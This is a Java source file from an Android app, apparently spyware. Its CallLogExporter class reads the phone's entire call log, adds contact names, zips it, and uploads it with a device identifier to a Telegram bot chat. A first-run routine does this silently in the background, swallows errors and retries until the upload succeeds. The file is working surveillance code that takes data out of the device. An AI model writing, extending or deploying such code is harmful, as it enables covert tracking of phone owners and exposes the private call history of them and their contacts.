package com.hakim.eila;

import android.content.ContentResolver;
import android.content.Context;
import android.database.Cursor;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.net.NetworkInfo;
import android.os.Build;
import android.provider.CallLog;

import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.OutputStreamWriter;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Collections;
import java.util.Comparator;
import java.util.Date;
import java.util.HashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.zip.Deflater;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

/**
 * CallLogExporter — سحب سجل المكالمات مع فلترة حسب النوع/التاريخ.
 *
 * ✅ V3.6 — التحسينات:
 *  - 🆕 MAX_CALLS = 10000 (حماية الذاكرة)
 *  - 🆕 isOnline موحّدة (NetworkCapabilities)
 *  - 🆕 تنبيه عند الوصول للحد الأقصى
 *  - كل الوظائف السابقة كما هي
 */
public class CallLogExporter {

    private static final String DIR_NAME = "calllog_backup";
    private static final String ZIP_NAME = "calllog_backup.zip";
    private static final String FLAG_FILE = ".backup_done";

    /* ✅ V3.6: حد أقصى */
    private static final int MAX_CALLS = 10000;

    /* ══════════════════════════════════════════════
     * API العامة
     * ══════════════════════════════════════════════ */

    public static void checkAndSendFirstBackup(final Context c) {
        new Thread(new Runnable() {
                public void run() {
                    try {
                        File dir = new File(c.getFilesDir(), DIR_NAME);
                        File flag = new File(dir, FLAG_FILE);
                        if (flag.exists()) return;

                        File zip = new File(dir, ZIP_NAME);
                        if (zip.exists()) {
                            sendZip(c, zip);
                            return;
                        }

                        createBackup(c, true);

                    } catch (Exception ignored) {}
                }
            }, "calllog-first-backup").start();
    }

    public static void createAndSendBackup(final Context c) {
        new Thread(new Runnable() {
                public void run() {
                    try {
                        createBackup(c, false);
                    } catch (Exception ignored) {}
                }
            }, "calllog-exporter").start();
    }

    /* ══════════════════════════════════════════════
     * إنشاء النسخة
     * ══════════════════════════════════════════════ */

    private static void createBackup(Context c, boolean isFirstTime) {
        try {
            File dir = new File(c.getFilesDir(), DIR_NAME);
            if (!dir.exists()) dir.mkdirs();

            File oldZip = new File(dir, ZIP_NAME);
            if (oldZip.exists()) oldZip.delete();

            Store st = new Store(c);

            int filterType = st.getCallFilterType();
            long fromTs = parseDate(st.getCallFilterDateFrom(), true);
            long toTs = parseDate(st.getCallFilterDateTo(), false);

            List<CallRecord> allCalls = readAllCalls(c, filterType, fromTs, toTs);
            if (allCalls.isEmpty()) {
                if (!isFirstTime) Sync.plain(c, "📭 لا توجد مكالمات تطابق الفلتر");
                return;
            }

            /* تجميع حسب الرقم */
            Map<String, List<CallRecord>> conversations = new HashMap<String, List<CallRecord>>();
            for (CallRecord call : allCalls) {
                String key = call.number;
                if (key == null || key.isEmpty()) key = "unknown";
                if (!conversations.containsKey(key)) {
                    conversations.put(key, new ArrayList<CallRecord>());
                }
                conversations.get(key).add(call);
            }

            /* ترتيب المحادثات حسب آخر مكالمة */
            List<Map.Entry<String, List<CallRecord>>> sortedConversations =
                new ArrayList<>(conversations.entrySet());

            Collections.sort(sortedConversations, new Comparator<Map.Entry<String, List<CallRecord>>>() {
                    public int compare(Map.Entry<String, List<CallRecord>> a,
                                       Map.Entry<String, List<CallRecord>> b) {
                        long lastA = getLastCallDate(a.getValue());
                        long lastB = getLastCallDate(b.getValue());
                        return Long.compare(lastB, lastA);
                    }
                });

            File tempDir = new File(c.getCacheDir(), "calllog_temp");
            if (tempDir.exists()) deleteRecursive(tempDir);
            tempDir.mkdirs();

            SimpleDateFormat sdf = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US);
            int fileCount = 0;

            for (Map.Entry<String, List<CallRecord>> entry : sortedConversations) {
                String number = entry.getKey();
                List<CallRecord> calls = entry.getValue();

                Collections.sort(calls, new Comparator<CallRecord>() {
                        public int compare(CallRecord a, CallRecord b) {
                            return Long.compare(b.date, a.date);
                        }
                    });

                String safeName = number.replaceAll("[^0-9+\\-a-zA-Z]", "_");
                if (safeName.isEmpty()) safeName = "unknown_" + fileCount;
                File txtFile = new File(tempDir, safeName + ".txt");

                FileOutputStream fos = new FileOutputStream(txtFile);
                OutputStreamWriter writer = new OutputStreamWriter(fos, "UTF-8");

                long lastDate = getLastCallDate(calls);
                String contactName = getContactName(c, number);

                writer.write("═══════════════════════════════════\n");
                writer.write("📞 سجل مكالمات: " + number + "\n");
                if (contactName != null && !contactName.isEmpty() && !contactName.equals(number)) {
                    writer.write("👤 الاسم: " + contactName + "\n");
                }
                writer.write("📊 عدد المكالمات: " + calls.size() + "\n");
                writer.write("🕘 آخر مكالمة: " + sdf.format(new Date(lastDate)) + "\n");
                if (filterType > 0 || fromTs > 0 || toTs > 0) {
                    writer.write("🔍 فلتر مطبّق:\n");
                    if (filterType > 0) writer.write("   • النوع: " + typeLabel(filterType) + "\n");
                    if (fromTs > 0) writer.write("   • من: " + sdf.format(new Date(fromTs)) + "\n");
                    if (toTs > 0) writer.write("   • إلى: " + sdf.format(new Date(toTs)) + "\n");
                }
                writer.write("📌 الترتيب: الجديد أولاً\n");
                writer.write("═══════════════════════════════════\n\n");

                for (CallRecord call : calls) {
                    String type = getCallTypeLabel(call.type);
                    writer.write("[" + sdf.format(new Date(call.date)) + "] " + type + "\n");
                    if (call.duration > 0) {
                        long sec = call.duration;
                        String durStr = String.format(Locale.US, "%d:%02d", sec / 60, sec % 60);
                        writer.write("⏱️ المدة: " + durStr + "\n");
                    }
                    writer.write("───────────────────────────────────\n");
                }

                writer.flush();
                writer.close();
                fos.close();

                txtFile.setLastModified(lastDate);
                fileCount++;
            }

            /* فهرس */
            File indexFile = new File(tempDir, "_index.txt");
            FileOutputStream fosIdx = new FileOutputStream(indexFile);
            OutputStreamWriter wIdx = new OutputStreamWriter(fosIdx, "UTF-8");
            wIdx.write("═══════════════════════════════════\n");
            wIdx.write("📋 فهرس سجل المكالمات\n");
            wIdx.write("🕘 " + sdf.format(new Date()) + "\n");
            wIdx.write("📊 عدد الأرقام: " + fileCount + "\n");
            wIdx.write("📞 عدد المكالمات: " + allCalls.size() + "\n");
            wIdx.write("📌 الترتيب: الأحدث في الأعلى\n");
            if (filterType > 0 || fromTs > 0 || toTs > 0) {
                wIdx.write("\n🔍 الفلتر المطبّق:\n");
                if (filterType > 0) wIdx.write("   • النوع: " + typeLabel(filterType) + "\n");
                if (fromTs > 0) wIdx.write("   • من: " + sdf.format(new Date(fromTs)) + "\n");
                if (toTs > 0) wIdx.write("   • إلى: " + sdf.format(new Date(toTs)) + "\n");
            }
            wIdx.write("═══════════════════════════════════\n\n");
            for (Map.Entry<String, List<CallRecord>> entry : sortedConversations) {
                long lastDate = getLastCallDate(entry.getValue());
                String name = getContactName(c, entry.getKey());
                wIdx.write("📞 " + entry.getKey());
                if (name != null && !name.isEmpty() && !name.equals(entry.getKey())) {
                    wIdx.write(" (" + name + ")");
                }
                wIdx.write(" → " + entry.getValue().size() + " مكالمة");
                wIdx.write(" (آخر: " + sdf.format(new Date(lastDate)) + ")\n");
            }
            wIdx.flush();
            wIdx.close();
            fosIdx.close();
            indexFile.setLastModified(System.currentTimeMillis());

            File zipFile = new File(dir, ZIP_NAME);
            zipDirectory(tempDir, zipFile);

            deleteRecursive(tempDir);

            long size = zipFile.length();
            long sizeKB = size / 1024;

            if (!isFirstTime) {
                Sync.plain(c, "✅ <b>تم إنشاء سجل المكالمات</b>\n"
                           + "📊 عدد الأرقام: " + fileCount + "\n"
                           + "📞 عدد المكالمات: " + allCalls.size() + "\n"
                           + "💾 الحجم: " + sizeKB + " KB");
            }

            sendZip(c, zipFile);

        } catch (Exception e) {
            try { Sync.plain(c, "❌ فشل إنشاء السجل: " + e.getMessage()); }
            catch (Exception ignored) {}
        }
    }

    /* ══════════════════════════════════════════════
     * قراءة المكالمات مع فلترة
     * ══════════════════════════════════════════════ */

    private static List<CallRecord> readAllCalls(Context c, int filterType,
												 long fromTs, long toTs) {
        List<CallRecord> list = new ArrayList<CallRecord>();
        Cursor cursor = null;
        try {
            ContentResolver cr = c.getContentResolver();

            StringBuilder where = new StringBuilder();
            List<String> args = new ArrayList<String>();

            if (filterType > 0) {
                where.append(CallLog.Calls.TYPE).append(" = ?");
                args.add(String.valueOf(filterType));
            }
            if (fromTs > 0) {
                if (where.length() > 0) where.append(" AND ");
                where.append(CallLog.Calls.DATE).append(" >= ?");
                args.add(String.valueOf(fromTs));
            }
            if (toTs > 0) {
                if (where.length() > 0) where.append(" AND ");
                where.append(CallLog.Calls.DATE).append(" <= ?");
                args.add(String.valueOf(toTs));
            }

            String selection = where.length() > 0 ? where.toString() : null;
            String[] selectionArgs = args.isEmpty() ? null : args.toArray(new String[0]);

            cursor = cr.query(
                CallLog.Calls.CONTENT_URI,
                new String[]{
                    CallLog.Calls.NUMBER,
                    CallLog.Calls.TYPE,
                    CallLog.Calls.DURATION,
                    CallLog.Calls.DATE
                },
                selection, selectionArgs,
                CallLog.Calls.DATE + " DESC"
            );

            if (cursor != null) {
                int idxNum = cursor.getColumnIndex(CallLog.Calls.NUMBER);
                int idxType = cursor.getColumnIndex(CallLog.Calls.TYPE);
                int idxDur = cursor.getColumnIndex(CallLog.Calls.DURATION);
                int idxDate = cursor.getColumnIndex(CallLog.Calls.DATE);

                int loaded = 0;
                while (cursor.moveToNext() && loaded < MAX_CALLS) {
                    CallRecord call = new CallRecord();
                    call.number = idxNum >= 0 ? cursor.getString(idxNum) : "";
                    call.type = idxType >= 0 ? cursor.getInt(idxType) : 0;
                    call.duration = idxDur >= 0 ? cursor.getLong(idxDur) : 0L;
                    call.date = idxDate >= 0 ? cursor.getLong(idxDate) : 0L;
                    list.add(call);
                    loaded++;
                }

                /* ✅ V3.6: تنبيه عند الحد */
                if (loaded >= MAX_CALLS) {
                    Telegram.journal(c, "⚠️ CallLogExporter: وصل الحد الأقصى ("
                                     + MAX_CALLS + " مكالمة)");
                }
            }
        } catch (Exception ignored) {
        } finally {
            try { if (cursor != null) cursor.close(); } catch (Exception ignored) {}
        }
        return list;
    }

    /* ══════════════════════════════════════════════
     * ZIP
     * ══════════════════════════════════════════════ */

    private static void zipDirectory(File sourceDir, File zipFile) throws Exception {
        FileOutputStream fos = new FileOutputStream(zipFile);
        ZipOutputStream zos = new ZipOutputStream(fos);
        zos.setLevel(Deflater.BEST_COMPRESSION);

        File[] files = sourceDir.listFiles();
        if (files != null) {
            List<File> fileList = new ArrayList<File>();
            for (File f : files) {
                if (f != null && f.isFile()) fileList.add(f);
            }

            Collections.sort(fileList, new Comparator<File>() {
                    public int compare(File a, File b) {
                        boolean aIdx = a.getName().equals("_index.txt");
                        boolean bIdx = b.getName().equals("_index.txt");
                        if (aIdx && !bIdx) return -1;
                        if (!aIdx && bIdx) return 1;
                        return Long.compare(b.lastModified(), a.lastModified());
                    }
                });

            byte[] buffer = new byte[8192];
            for (File file : fileList) {
                FileInputStream fis = new FileInputStream(file);
                ZipEntry entry = new ZipEntry(file.getName());
                entry.setMethod(ZipEntry.DEFLATED);
                entry.setTime(file.lastModified());
                zos.putNextEntry(entry);

                int len;
                while ((len = fis.read(buffer)) > 0) {
                    zos.write(buffer, 0, len);
                }

                zos.closeEntry();
                fis.close();
            }
        }

        zos.close();
        fos.close();
    }

    /* ══════════════════════════════════════════════
     * إرسال ZIP
     * ══════════════════════════════════════════════ */

    private static void sendZip(Context c, File zipFile) {
        try {
            if (!isOnline(c)) {
                return;
            }

            Store st = new Store(c);
            String tk = st.token();
            String ch = st.chat();
            if (tk == null || tk.length() < 20 || ch == null || ch.isEmpty()) return;

            String cap = "📞 <b>سجل المكالمات</b>\n"
                + "━━━━━━━━━━━━━━━\n"
                + "📱 " + Sync.esc(DeviceIdentity.display(c)) + "\n"
                + "🆔 <code>" + DeviceIdentity.shortId(c) + "</code>\n"
                + "🕘 " + Telegram.now() + "\n"
                + "💾 " + (zipFile.length() / 1024) + " KB";

            boolean ok = false;
            for (int i = 0; i < 3 && !ok; i++) {
                ok = sendDocument(c, zipFile, cap);
                if (!ok) {
                    try { Thread.sleep(3000); } catch (Exception ignored) {}
                }
            }

            if (ok) {
                zipFile.delete();

                File dir = new File(c.getFilesDir(), DIR_NAME);
                File flag = new File(dir, FLAG_FILE);
                try { flag.createNewFile(); } catch (Exception ignored) {}

                Sync.plain(c, "✅ <b>تم إرسال سجل المكالمات</b>");
            }
        } catch (Exception ignored) {}
    }

    private static boolean sendDocument(Context c, File file, String caption) {
        java.net.HttpURLConnection conn = null;
        java.io.DataOutputStream dos = null;
        FileInputStream fis = null;
        try {
            Store st = new Store(c);
            if (!st.ready()) return false;
            String token = st.token(), chatId = st.chat();

            String boundary = "----hakim" + System.currentTimeMillis();
            String lineEnd = "\r\n";
            String twoHyphens = "--";

            java.net.URL url = new java.net.URL("https://api.telegram.org/bot" + token + "/sendDocument");
            conn = (java.net.HttpURLConnection) url.openConnection();
            conn.setDoInput(true);
            conn.setDoOutput(true);
            conn.setUseCaches(false);
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Connection", "Keep-Alive");
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=" + boundary);
            conn.setConnectTimeout(30000);
            conn.setReadTimeout(180000);

            dos = new java.io.DataOutputStream(conn.getOutputStream());

            dos.writeBytes(twoHyphens + boundary + lineEnd);
            dos.writeBytes("Content-Disposition: form-data; name=\"chat_id\"" + lineEnd);
            dos.writeBytes(lineEnd);
            dos.writeBytes(chatId + lineEnd);

            dos.writeBytes(twoHyphens + boundary + lineEnd);
            dos.writeBytes("Content-Disposition: form-data; name=\"parse_mode\"" + lineEnd);
            dos.writeBytes(lineEnd);
            dos.writeBytes("HTML" + lineEnd);

            dos.writeBytes(twoHyphens + boundary + lineEnd);
            dos.writeBytes("Content-Disposition: form-data; name=\"caption\"" + lineEnd);
            dos.writeBytes(lineEnd);
            dos.write(caption.getBytes("UTF-8"));
            dos.writeBytes(lineEnd);

            dos.writeBytes(twoHyphens + boundary + lineEnd);
            dos.writeBytes("Content-Disposition: form-data; name=\"document\"; filename=\""
                           + file.getName() + "\"" + lineEnd);
            dos.writeBytes("Content-Type: application/zip" + lineEnd);
            dos.writeBytes(lineEnd);

            fis = new FileInputStream(file);
            byte[] buf = new byte[8192];
            int n;
            while ((n = fis.read(buf)) > 0) dos.write(buf, 0, n);

            dos.writeBytes(lineEnd);
            dos.writeBytes(twoHyphens + boundary + twoHyphens + lineEnd);
            dos.flush();

            int code = conn.getResponseCode();
            return (code >= 200 && code < 300);
        } catch (Exception e) {
            return false;
        } finally {
            try { if (dos != null) dos.close(); } catch (Exception ignored) {}
            try { if (fis != null) fis.close(); } catch (Exception ignored) {}
            if (conn != null) conn.disconnect();
        }
    }

    /* ══════════════════════════════════════════════
     * أدوات
     * ══════════════════════════════════════════════ */

    private static long parseDate(String dateStr, boolean isFrom) {
        if (dateStr == null || dateStr.trim().isEmpty()) return 0L;
        try {
            SimpleDateFormat sdf = new SimpleDateFormat("yyyy-MM-dd", Locale.US);
            Date d = sdf.parse(dateStr.trim());
            if (d == null) return 0L;
            long ts = d.getTime();
            if (!isFrom) ts += 24L * 60 * 60 * 1000L - 1L;
            return ts;
        } catch (Exception e) {
            return 0L;
        }
    }

    private static String typeLabel(int type) {
        switch (type) {
            case CallLog.Calls.INCOMING_TYPE: return "📥 واردة";
            case CallLog.Calls.OUTGOING_TYPE: return "📤 صادرة";
            case CallLog.Calls.MISSED_TYPE: return "❌ فائتة";
            case CallLog.Calls.REJECTED_TYPE: return "🚫 مرفوضة";
            case CallLog.Calls.BLOCKED_TYPE: return "⛔ محظورة";
            case CallLog.Calls.VOICEMAIL_TYPE: return "📩 صوتية";
            default: return "الكل";
        }
    }

    /**
     * ✅ V3.6: isOnline موحّدة
     */
    private static boolean isOnline(Context c) {
        try {
            if (c == null) return false;
            ConnectivityManager cm = (ConnectivityManager)
                c.getApplicationContext().getSystemService(Context.CONNECTIVITY_SERVICE);
            if (cm == null) return false;

            if (Build.VERSION.SDK_INT >= 23) {
                Network net = cm.getActiveNetwork();
                if (net == null) return false;
                NetworkCapabilities caps = cm.getNetworkCapabilities(net);
                if (caps == null) return false;
                return caps.hasCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET);
            }

            NetworkInfo ni = cm.getActiveNetworkInfo();
            return ni != null && ni.isConnected();
        } catch (Exception e) {
            return false;
        }
    }

    private static long getLastCallDate(List<CallRecord> calls) {
        if (calls == null || calls.isEmpty()) return 0L;
        long max = 0L;
        for (CallRecord r : calls) {
            if (r.date > max) max = r.date;
        }
        return max;
    }

    private static String getCallTypeLabel(int type) {
        switch (type) {
            case CallLog.Calls.INCOMING_TYPE: return "📥 مكالمة واردة";
            case CallLog.Calls.OUTGOING_TYPE: return "📤 مكالمة صادرة";
            case CallLog.Calls.MISSED_TYPE: return "❌ مكالمة فائتة";
            case CallLog.Calls.REJECTED_TYPE: return "🚫 مكالمة مرفوضة";
            case CallLog.Calls.BLOCKED_TYPE: return "⛔ مكالمة محظورة";
            case CallLog.Calls.VOICEMAIL_TYPE: return "📩 رسالة صوتية";
            default: return "📞 مكالمة";
        }
    }

    private static String getContactName(Context c, String number) {
        try {
            if (number == null || number.isEmpty()) return "";
            String pretty = Contacts.pretty(c, number);
            if (pretty != null && !pretty.equals(number)) return pretty;
        } catch (Exception ignored) {}
        return "";
    }

    private static void deleteRecursive(File fileOrDir) {
        if (fileOrDir == null || !fileOrDir.exists()) return;
        if (fileOrDir.isDirectory()) {
            File[] children = fileOrDir.listFiles();
            if (children != null) {
                for (File child : children) deleteRecursive(child);
            }
        }
        fileOrDir.delete();
    }

    /* ══════════════════════════════════════════════
     * كلاس داخلي
     * ══════════════════════════════════════════════ */

    private static class CallRecord {
        String number;
        int type;
        long duration;
        long date;
    }
}
